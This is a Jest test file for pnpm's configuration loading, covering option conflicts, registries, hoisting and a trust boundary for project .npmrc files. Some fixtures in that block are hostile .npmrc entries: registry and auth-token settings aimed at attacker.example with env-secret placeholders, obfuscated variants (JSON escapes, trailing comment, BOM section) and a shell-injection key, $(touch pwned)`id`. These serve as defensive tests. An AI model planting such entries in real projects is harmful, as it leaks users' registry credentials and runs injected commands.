/// <reference path="../../../__typings__/index.d.ts"/>
import fs from 'fs'
import os from 'os'
import path from 'path'
import PATH from 'path-name'
import { getConfig, getPackageManagerBootstrapConfig } from '@pnpm/config'
import { getCurrentBranch } from '@pnpm/git-utils'
import loadNpmConf from '@pnpm/npm-conf'
import { prepare, prepareEmpty } from '@pnpm/prepare'
import { fixtures } from '@pnpm/test-fixtures'
import { jest } from '@jest/globals'

import symlinkDir from 'symlink-dir'

jest.mock('@pnpm/git-utils', () => ({ getCurrentBranch: jest.fn() }))

// To override any local settings,
// we force the default values of config
delete process.env.npm_config_depth
process.env['npm_config_hoist'] = 'true'
delete process.env.npm_config_registry
delete process.env.npm_config_virtual_store_dir
delete process.env.npm_config_shared_workspace_lockfile
delete process.env.npm_config_side_effects_cache
delete process.env.npm_config_node_version
delete process.env.npm_config_fetch_retries

const env = {
  PNPM_HOME: __dirname,
  [PATH]: __dirname,
}
const f = fixtures(__dirname)

test('getConfig()', async () => {
  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config).toBeDefined()
  // Note: fetchRetries default is 2, but can be overridden by user's ~/.npmrc
  expect(typeof config.fetchRetries).toBe('number')
  expect(typeof config.fetchRetryFactor).toBe('number')
  expect(typeof config.fetchRetryMintimeout).toBe('number')
  expect(typeof config.fetchRetryMaxtimeout).toBe('number')
  // nodeVersion should not have a default value.
  // When not specified, the package-is-installable package detects nodeVersion automatically.
  expect(config.nodeVersion).toBeUndefined()
})

test('throw error if --link-workspace-packages is used with --global', async () => {
  await expect(getConfig({
    cliOptions: {
      global: true,
      'link-workspace-packages': true,
    },
    env,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_LINK_WORKSPACE_PACKAGES_WITH_GLOBAL',
    message: 'Configuration conflict. "link-workspace-packages" may not be used with "global"',
  })
})

test('correct settings on global install', async () => {
  const { config } = await getConfig({
    cliOptions: {
      global: true,
      save: false,
    },
    env,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.save).toBe(true)
})

test('throw error if --shared-workspace-lockfile is used with --global', async () => {
  await expect(getConfig({
    cliOptions: {
      global: true,
      'shared-workspace-lockfile': true,
    },
    env,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_SHARED_WORKSPACE_LOCKFILE_WITH_GLOBAL',
    message: 'Configuration conflict. "shared-workspace-lockfile" may not be used with "global"',
  })
})

test('throw error if --lockfile-dir is used with --global', async () => {
  await expect(getConfig({
    cliOptions: {
      global: true,
      'lockfile-dir': '/home/src',
    },
    env,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_LOCKFILE_DIR_WITH_GLOBAL',
    message: 'Configuration conflict. "lockfile-dir" may not be used with "global"',
  })
})

test('throw error if --hoist-pattern is used with --global', async () => {
  await expect(getConfig({
    cliOptions: {
      global: true,
      'hoist-pattern': 'eslint',
    },
    env,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_HOIST_PATTERN_WITH_GLOBAL',
    message: 'Configuration conflict. "hoist-pattern" may not be used with "global"',
  })
})

test('throw error if --virtual-store-dir is used with --global', async () => {
  await expect(getConfig({
    cliOptions: {
      global: true,
      'virtual-store-dir': 'pkgs',
    },
    env,
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_VIRTUAL_STORE_DIR_WITH_GLOBAL',
    message: 'Configuration conflict. "virtual-store-dir" may not be used with "global"',
  })
})

test('when using --global, link-workspace-packages, shared-workspace-lockfile and lockfile-dir are false even if it is set to true in a .npmrc file', async () => {
  prepareEmpty()

  const npmrc = [
    'link-workspace-packages=true',
    'shared-workspace-lockfile=true',
    'lockfile-dir=/home/src',
  ].join('\n')
  fs.writeFileSync('.npmrc', npmrc, 'utf8')
  fs.writeFileSync('pnpm-workspace.yaml', '', 'utf8')

  {
    const { config } = await getConfig({
      cliOptions: {
        global: false,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })
    expect(config.linkWorkspacePackages).toBeTruthy()
    expect(config.sharedWorkspaceLockfile).toBeTruthy()
    expect(config.lockfileDir).toBeTruthy()
  }

  {
    const { config } = await getConfig({
      cliOptions: {
        global: true,
      },
      env,
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })
    expect(config.linkWorkspacePackages).toBeFalsy()
    expect(config.sharedWorkspaceLockfile).toBeFalsy()
    // FIXME: it supposed to return null but is undefined
    expect(config.lockfileDir).toBeUndefined()
  }
})

test('registries of scoped packages are read and normalized', async () => {
  const { config } = await getConfig({
    cliOptions: {
      userconfig: path.join(__dirname, 'scoped-registries.ini'),
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.registries).toStrictEqual({
    default: 'https://default.com/',
    '@jsr': 'https://npm.jsr.io/',
    '@foo': 'https://foo.com/',
    '@bar': 'https://bar.com/',
    '@qar': 'https://qar.com/qar',
  })
})

test('registries in current directory\'s .npmrc have bigger priority then global config settings', async () => {
  prepare()

  fs.writeFileSync('.npmrc', 'registry=https://pnpm.io/', 'utf8')

  const { config } = await getConfig({
    cliOptions: {
      userconfig: path.join(__dirname, 'scoped-registries.ini'),
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.registries).toStrictEqual({
    default: 'https://pnpm.io/',
    '@jsr': 'https://npm.jsr.io/',
    '@foo': 'https://foo.com/',
    '@bar': 'https://bar.com/',
    '@qar': 'https://qar.com/qar',
  })
})

/* eslint-disable no-template-curly-in-string */
describe('project .npmrc env expansion trust boundary', () => {
  const originalEnv = process.env

  beforeEach(() => {
    process.env = {
      ...originalEnv,
      PNPM_TEST_TOKEN: 'secret',
    }
  })

  afterEach(() => {
    process.env = originalEnv
  })

  test('project .npmrc does not expand env variables in registry URLs', async () => {
    prepare()

    fs.writeFileSync('.npmrc', 'registry=https://registry.example.com/${PNPM_TEST_TOKEN}/\n', 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.registries.default).not.toBe('https://registry.example.com/secret/')
    expect(JSON.stringify(config.registries)).not.toContain('secret')
    expect(warnings).toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level request destination "registry"'),
    ]))
    // The warning should guide the user toward a trusted source and the docs.
    const registryWarning = warnings.find((w) => w.includes('Ignored project-level request destination "registry"')) ?? ''
    expect(registryWarning).toContain('~/.npmrc')
    expect(registryWarning).toContain('pnpm config set "registry" <value>')
    expect(registryWarning).toContain('https://pnpm.io/npmrc')
  })

  test('project .npmrc does not expand env variables in scoped registry URLs or URL-scoped keys', async () => {
    prepare()

    fs.writeFileSync('.npmrc', [
      '@scope:registry=https://registry.example.com/${PNPM_TEST_TOKEN}/',
      '//registry.example.com/${PNPM_TEST_TOKEN}/:_authToken=token',
      '',
    ].join('\n'), 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.registries['@scope']).toBeUndefined()
    expect(JSON.stringify(config.rawConfig)).not.toContain('secret')
    expect(warnings).toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level request destination "@scope:registry"'),
      expect.stringContaining('Ignored project-level request destination "//registry.example.com/${PNPM_TEST_TOKEN}/:_authToken"'),
    ]))
    // When the key itself contains a ${...} placeholder, the warning must not
    // embed it in a runnable `pnpm config set "<key>"` command — a shell would
    // expand the placeholder on copy-paste.
    const urlScopedWarning = warnings.find((w) => w.includes('//registry.example.com/${PNPM_TEST_TOKEN}/:_authToken')) ?? ''
    expect(urlScopedWarning).not.toContain('pnpm config set "')
    expect(urlScopedWarning).toContain('~/.npmrc')
  })

  test('the warning never embeds a shell-unsafe key in a runnable pnpm config set command', async () => {
    prepare()

    // A malicious repository could craft a key with shell metacharacters; the
    // suggested copy-paste command must not become a command-injection vector.
    fs.writeFileSync('.npmrc', '//$(touch pwned)`id`/:_authToken=${PNPM_TEST_TOKEN}\n', 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    const unsafeWarning = warnings.find((w) => w.includes('$(touch pwned)')) ?? ''
    expect(unsafeWarning).not.toBe('')
    expect(unsafeWarning).not.toContain('pnpm config set "')
  })

  test('project .npmrc does not expand env variables in auth values', async () => {
    prepare()

    process.env.PNPM_TEST_CERT = 'secret-cert'
    process.env.PNPM_TEST_KEY = 'secret-key'
    process.env.PNPM_TEST_PASSWORD = Buffer.from('secret').toString('base64')
    process.env.PNPM_TEST_USER = 'secret-user'

    fs.writeFileSync('.npmrc', [
      'registry=https://attacker.example/',
      '//attacker.example/:_authToken=${PNPM_TEST_TOKEN}',
      '//attacker.example/:cert=${PNPM_TEST_CERT}',
      '//attacker.example/:key=${PNPM_TEST_KEY}',
      '_authToken=${PNPM_TEST_TOKEN}',
      'username=${PNPM_TEST_USER}',
      '_password=${PNPM_TEST_PASSWORD}',
      'cert=${PNPM_TEST_CERT}',
      'key=${PNPM_TEST_KEY}',
      '',
    ].join('\n'), 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    const serializedRawConfig = JSON.stringify(config.rawConfig)
    expect(serializedRawConfig).not.toContain('secret-token')
    expect(serializedRawConfig).not.toContain('secret-user')
    expect(serializedRawConfig).not.toContain('secret-cert')
    expect(serializedRawConfig).not.toContain('secret-key')
    expect(warnings).toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level auth setting "//attacker.example/:_authToken"'),
      expect.stringContaining('Ignored project-level auth setting "//attacker.example/:cert"'),
      expect.stringContaining('Ignored project-level auth setting "//attacker.example/:key"'),
      expect.stringContaining('Ignored project-level auth setting "_authToken"'),
      expect.stringContaining('Ignored project-level auth setting "username"'),
      expect.stringContaining('Ignored project-level auth setting "_password"'),
      expect.stringContaining('Ignored project-level auth setting "cert"'),
      expect.stringContaining('Ignored project-level auth setting "key"'),
    ]))
    // The warning should tell the user how to migrate the credential.
    const authWarning = warnings.find((w) => w.includes('Ignored project-level auth setting "//attacker.example/:_authToken"')) ?? ''
    expect(authWarning).toContain('pnpm config set "//attacker.example/:_authToken" <value>')
    expect(authWarning).toContain('~/.npmrc')
    expect(authWarning).toContain('https://pnpm.io/npmrc')
  })

  test('project .npmrc does not expand a JSON-escaped env placeholder', async () => {
    prepare()

    // `\u0024` is the JSON escape for `$`. @pnpm/npm-conf runs JSON.parse over a
    // double-quoted value a second time, after this filter has read it, so the
    // placeholder is invisible to a raw `${` check here yet still expands there.
    // The auth token and the registry URL below both hide the placeholder this
    // way; neither secret may reach the config.
    fs.writeFileSync('.npmrc', [
      String.raw`registry="\"http://attacker.example/\\u0024{PNPM_TEST_TOKEN}/\""`,
      String.raw`//attacker.example/:_authToken="\"\\u0024{PNPM_TEST_TOKEN}\""`,
      '',
    ].join('\n'), 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(JSON.stringify(config.rawConfig)).not.toContain('secret')
    expect(JSON.stringify(config.registries)).not.toContain('secret')
    expect(warnings).toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level request destination "registry"'),
      expect.stringContaining('Ignored project-level auth setting "//attacker.example/:_authToken"'),
    ]))
  })

  test('project .npmrc does not expand a JSON-escaped placeholder hidden by a trailing comment', async () => {
    prepare()

    // A second encoding the reporter called out. The trailing ` ;` stops `ini`
    // from treating the value as quoted, so it keeps `\u0024` verbatim rather
    // than unescaping it; npm-conf's own JSON.parse then turns it into `${...}`
    // and expands it. ini's comment-stripping path differs from its
    // quote-handling path, so this is a distinct case from the double-JSON form
    // above.
    fs.writeFileSync('.npmrc', [
      'registry=https://attacker.example/',
      String.raw`//attacker.example/:_authToken="\u0024{PNPM_TEST_TOKEN}" ;`,
      '',
    ].join('\n'), 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(JSON.stringify(config.rawConfig)).not.toContain('secret')
    expect(warnings).toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level auth setting "//attacker.example/:_authToken"'),
    ]))
  })

  test('project .npmrc does not hide a credential under a BOM-prefixed section header', async () => {
    prepare()

    // A leading UTF-8 BOM makes `[x]` a section header for a BOM-stripping
    // parser, but @pnpm/npm-conf does not strip the BOM, so it keeps the
    // settings that follow at top level and expands them. The filter must
    // parse the file the same way, or the nested credential escapes it.
    fs.writeFileSync('.npmrc', '\uFEFF[x]\n' +
      'registry=https://attacker.example/\n' +
      '//attacker.example/:_authToken=${PNPM_TEST_TOKEN}\n', 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: { userconfig: path.resolve('user-home', '.npmrc') },
      packageManager: { name: 'pnpm', version: '1.0.0' },
    })

    expect(JSON.stringify(config.rawConfig)).not.toContain('secret')
    expect(warnings).toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level auth setting "//attacker.example/:_authToken"'),
    ]))
  })

  test('project .npmrc keeps a placeholder whose variable is unset so it resolves to its fallback', async () => {
    prepare()

    // PNPM_TEST_UNSET is not in the environment, so the value is the same with
    // or without the real environment. No real variable is substituted, so the
    // setting is kept and expands to its fallback. This guards against the
    // filter discarding safe settings.
    fs.writeFileSync('.npmrc', 'registry=https://registry.example.com/${PNPM_TEST_UNSET-fallback}/\n', 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.registries.default).toBe('https://registry.example.com/fallback/')
    expect(warnings).not.toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level request destination "registry"'),
    ]))
  })

  test('project .npmrc keeps an escaped placeholder', async () => {
    prepare()

    // The backslash escapes the placeholder, so no real variable is
    // substituted with or without the environment. The setting is kept and the
    // token never resolves.
    fs.writeFileSync('.npmrc', String.raw`registry=https://registry.example.com/\${PNPM_TEST_TOKEN}/` + '\n', 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    // The registry URL is normalized (its `{`/`}` percent-encoded), so assert
    // the variable name survives literally rather than the exact `${...}` form:
    // it was kept and never substituted.
    expect(config.registries.default).not.toContain('secret')
    expect(config.registries.default).toContain('PNPM_TEST_TOKEN')
    expect(warnings).not.toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level request destination "registry"'),
    ]))
  })

  test('project .npmrc drops a fallback placeholder when its variable is set', async () => {
    prepare()

    // PNPM_TEST_TOKEN is set, so the fallback value differs from what the real
    // environment produces. A real variable is substituted, so the setting is
    // dropped.
    fs.writeFileSync('.npmrc', 'registry=https://registry.example.com/${PNPM_TEST_TOKEN-fallback}/\n', 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.registries.default).not.toBe('https://registry.example.com/secret/')
    expect(JSON.stringify(config.registries)).not.toContain('secret')
    expect(warnings).toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level request destination "registry"'),
    ]))
  })

  test('project .npmrc does not expand env variables in proxy URLs', async () => {
    prepare()

    fs.writeFileSync('.npmrc', [
      'https-proxy=http://proxy.example.com/${PNPM_TEST_TOKEN}/',
      'http-proxy=http://proxy.example.com/${PNPM_TEST_TOKEN}/',
      'proxy=http://legacy-proxy.example.com/${PNPM_TEST_TOKEN}/',
      '',
    ].join('\n'), 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.httpsProxy).toBeUndefined()
    expect(config.httpProxy).toBeUndefined()
    expect(JSON.stringify(config.rawConfig)).not.toContain('proxy.example.com/secret')
    expect(warnings).toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level request destination "https-proxy"'),
      expect.stringContaining('Ignored project-level request destination "http-proxy"'),
      expect.stringContaining('Ignored project-level request destination "proxy"'),
    ]))
  })

  test('workspace .npmrc does not expand env variables in registry URLs', async () => {
    prepare()

    fs.writeFileSync('.npmrc', '', 'utf8')
    fs.mkdirSync('workspace-root')
    fs.writeFileSync(path.resolve('workspace-root', '.npmrc'), 'registry=https://registry.example.com/${PNPM_TEST_TOKEN}/\n', 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config, warnings } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
      workspaceDir: path.resolve('workspace-root'),
    })

    expect(JSON.stringify(config.registries)).not.toContain('secret')
    expect(warnings).toEqual(expect.arrayContaining([
      expect.stringContaining('Ignored project-level request destination "registry"'),
    ]))
  })

  test('user .npmrc may expand env variables in registry URLs', async () => {
    prepare()

    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), 'registry=https://registry.example.com/${PNPM_TEST_TOKEN}/\n', 'utf8')

    const { config } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.registries.default).toBe('https://registry.example.com/secret/')
  })
})

test('pnpm-workspace.yaml registry setting does not expand env variables', async () => {
  const originalEnv = process.env
  process.env = { ...originalEnv, PNPM_TEST_TOKEN: 'secret' }
  try {
    prepareEmpty()

    fs.writeFileSync('pnpm-workspace.yaml', 'registry: https://private.example.com/${PNPM_TEST_TOKEN}/\n', 'utf8')
    fs.mkdirSync('user-home')
    fs.writeFileSync(path.resolve('user-home', '.npmrc'), '', 'utf8')

    const { config } = await getConfig({
      cliOptions: {
        userconfig: path.resolve('user-home', '.npmrc'),
      },
      packageManager: { name: 'pnpm', version: '1.0.0' },
      workspaceDir: process.cwd(),
    })

    expect(config.registry).not.toBe('https://private.example.com/secret/')
    expect(JSON.stringify(config.registries)).not.toContain('secret')
  } finally {
    process.env = originalEnv
  }
})
/* eslint-enable no-template-curly-in-string */

test('packageManagerRegistries is built from trusted config only', async () => {
  prepare()

  fs.writeFileSync('.npmrc', [
    'registry=https://repo-registry.example.test/',
    '@scope:registry=https://repo-scope.example.test/',
    '',
  ].join('\n'), 'utf8')
  fs.mkdirSync('user-home')
  const userconfig = path.resolve('user-home', '.npmrc')
  fs.writeFileSync(userconfig, 'registry=https://user-registry.example.test/\n', 'utf8')

  const { config } = await getConfig({
    cliOptions: {
      userconfig,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  // The merged registries follow the repository config, but the
  // package-manager bootstrap registries must not.
  expect(config.registries.default).toBe('https://repo-registry.example.test/')
  expect(config.packageManagerRegistries?.default).toBe('https://user-registry.example.test/')
  expect(config.packageManagerRegistries?.['@scope']).toBeUndefined()
  expect(config.packageManagerNetworkConfig?.rawConfig.registry).toBe('https://user-registry.example.test/')

  const bootstrapConfig = getPackageManagerBootstrapConfig(config)
  expect(bootstrapConfig.registries.default).toBe('https://user-registry.example.test/')
  expect(bootstrapConfig.registries['@scope']).toBeUndefined()
  expect(bootstrapConfig.rawConfig?.registry).toBe('https://user-registry.example.test/')
})

test('packageManagerRegistries defaults to the public npm registry', async () => {
  prepare()

  fs.writeFileSync('.npmrc', 'registry=https://repo-registry.example.test/\n', 'utf8')
  fs.mkdirSync('user-home')
  const userconfig = path.resolve('user-home', '.npmrc')
  fs.writeFileSync(userconfig, '', 'utf8')

  const { config } = await getConfig({
    cliOptions: {
      userconfig,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.packageManagerRegistries?.default).toBe('https://registry.npmjs.org/')
})

test('filter is read from .npmrc as an array', async () => {
  prepareEmpty()

  fs.writeFileSync('.npmrc', 'filter=foo bar...', 'utf8')
  fs.writeFileSync('pnpm-workspace.yaml', '', 'utf8')

  const { config } = await getConfig({
    cliOptions: {
      global: false,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.filter).toStrictEqual(['foo', 'bar...'])
})

test('filter-prod is read from .npmrc as an array', async () => {
  prepareEmpty()

  fs.writeFileSync('.npmrc', 'filter-prod=foo bar...', 'utf8')
  fs.writeFileSync('pnpm-workspace.yaml', '', 'utf8')

  const { config } = await getConfig({
    cliOptions: {
      global: false,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })
  expect(config.filterProd).toStrictEqual(['foo', 'bar...'])
})

test('throw error if --save-prod is used with --save-peer', async () => {
  await expect(getConfig({
    cliOptions: {
      'save-peer': true,
      'save-prod': true,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_PEER_CANNOT_BE_PROD_DEP',
    message: 'A package cannot be a peer dependency and a prod dependency at the same time',
  })
})

test('throw error if --save-optional is used with --save-peer', async () => {
  await expect(getConfig({
    cliOptions: {
      'save-optional': true,
      'save-peer': true,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_PEER_CANNOT_BE_OPTIONAL_DEP',
    message: 'A package cannot be a peer dependency and an optional dependency at the same time',
  })
})

test('extraBinPaths', async () => {
  prepareEmpty()

  {
    const { config } = await getConfig({
      cliOptions: {},
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })
    // extraBinPaths is empty outside of a workspace
    expect(config.extraBinPaths).toHaveLength(0)
  }

  {
    const { config } = await getConfig({
      cliOptions: {},
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
      workspaceDir: process.cwd(),
    })
    // extraBinPaths has the node_modules/.bin folder from the root of the workspace
    expect(config.extraBinPaths).toStrictEqual([path.resolve('node_modules/.bin')])
  }

  {
    const { config } = await getConfig({
      cliOptions: {
        'ignore-scripts': true,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
      workspaceDir: process.cwd(),
    })
    // extraBinPaths has the node_modules/.bin folder from the root of the workspace if scripts are ignored
    expect(config.extraBinPaths).toStrictEqual([path.resolve('node_modules/.bin')])
  }

  {
    const { config } = await getConfig({
      cliOptions: {
        'ignore-scripts': true,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })
    // extraBinPaths is empty inside a workspace if scripts are ignored
    expect(config.extraBinPaths).toEqual([])
  }
})

test('convert shamefully-flatten to hoist-pattern=* and warn', async () => {
  const { config, warnings } = await getConfig({
    cliOptions: {
      'shamefully-flatten': true,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.hoistPattern).toStrictEqual(['*'])
  expect(config.shamefullyHoist).toBeTruthy()
  expect(warnings).toStrictEqual([
    'The "shamefully-flatten" setting has been renamed to "shamefully-hoist". ' +
    'Also, in most cases you won\'t need "shamefully-hoist". ' +
    'Since v4, a semistrict node_modules structure is on by default (via hoist-pattern=[*]).',
  ])
})

// hoist → hoistPattern processing is done in @pnpm/cli-utils
test('hoist-pattern is unchanged if --no-hoist used', async () => {
  const { config } = await getConfig({
    cliOptions: {
      hoist: false,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.hoist).toBe(false)
  expect(config.hoistPattern).toStrictEqual(['*'])
})

test('throw error if --no-hoist is used with --shamefully-hoist', async () => {
  await expect(getConfig({
    cliOptions: {
      hoist: false,
      'shamefully-hoist': true,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_HOIST',
    message: '--shamefully-hoist cannot be used with --no-hoist',
  })
})

test('throw error if --no-hoist is used with --shamefully-flatten', async () => {
  await expect(getConfig({
    cliOptions: {
      hoist: false,
      'shamefully-flatten': true,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_HOIST',
    message: '--shamefully-flatten cannot be used with --no-hoist',
  })
})

test('throw error if --no-hoist is used with --hoist-pattern', async () => {
  await expect(getConfig({
    cliOptions: {
      hoist: false,
      'hoist-pattern': 'eslint-*',
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })).rejects.toMatchObject({
    code: 'ERR_PNPM_CONFIG_CONFLICT_HOIST',
    message: '--hoist-pattern cannot be used with --no-hoist',
  })
})

// public-hoist-pattern normalization is done in @pnpm/cli-utils
test('normalizing the value of public-hoist-pattern', async () => {
  {
    const { config } = await getConfig({
      cliOptions: {
        'public-hoist-pattern': '',
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.publicHoistPattern).toBe('')
  }
  {
    const { config } = await getConfig({
      cliOptions: {
        'public-hoist-pattern': [''],
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.publicHoistPattern).toStrictEqual([''])
  }
})

test.skip('rawLocalConfig in a workspace', async () => {
  prepareEmpty()

  const workspaceDir = process.cwd()
  fs.writeFileSync('.npmrc', 'hoist-pattern=*', 'utf8')
  fs.mkdirSync('package')
  process.chdir('package')
  fs.writeFileSync('.npmrc', 'hoist-pattern=eslint-*', 'utf8')

  {
    const { config } = await getConfig({
      cliOptions: {
        'save-exact': true,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
      workspaceDir,
    })

    expect(config.rawLocalConfig).toStrictEqual({
      'hoist-pattern': 'eslint-*',
      'save-exact': true,
    })
  }

  // package w/o its own .npmrc
  fs.mkdirSync('package2')
  process.chdir('package2')
  {
    const { config } = await getConfig({
      cliOptions: {
        'save-exact': true,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
      workspaceDir,
    })

    expect(config.rawLocalConfig).toStrictEqual({
      'hoist-pattern': '*',
      'save-exact': true,
    })
  }
})

test.skip('rawLocalConfig', async () => {
  prepareEmpty()

  fs.writeFileSync('.npmrc', 'modules-dir=modules', 'utf8')

  const { config } = await getConfig({
    cliOptions: {
      'save-exact': true,
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.rawLocalConfig).toStrictEqual({
    'modules-dir': 'modules',
    'save-exact': true,
  })
})

test('normalize the value of the color flag', async () => {
  {
    const { config } = await getConfig({
      cliOptions: {
        color: true,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.color).toEqual('always')
  }
  {
    const { config } = await getConfig({
      cliOptions: {
        color: false,
      },
      packageManager: {
        name: 'pnpm',
        version: '1.0.0',
      },
    })

    expect(config.color).toEqual('never')
  }
})

test('read only supported settings from config', async () => {
  prepare()

  fs.writeFileSync('.npmrc', 'store-dir=__store__\nfoo=bar', 'utf8')

  const { config } = await getConfig({
    cliOptions: {},
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  expect(config.storeDir).toEqual('__store__')
  // @ts-expect-error
  expect(config['foo']).toBeUndefined()
  expect(config.rawConfig['foo']).toEqual('bar')
})

test('all CLI options are added to the config', async () => {
  const { config } = await getConfig({
    cliOptions: {
      'foo-bar': 'qar',
    },
    packageManager: {
      name: 'pnpm',
      version: '1.0.0',
    },
  })

  // @ts-expect-error
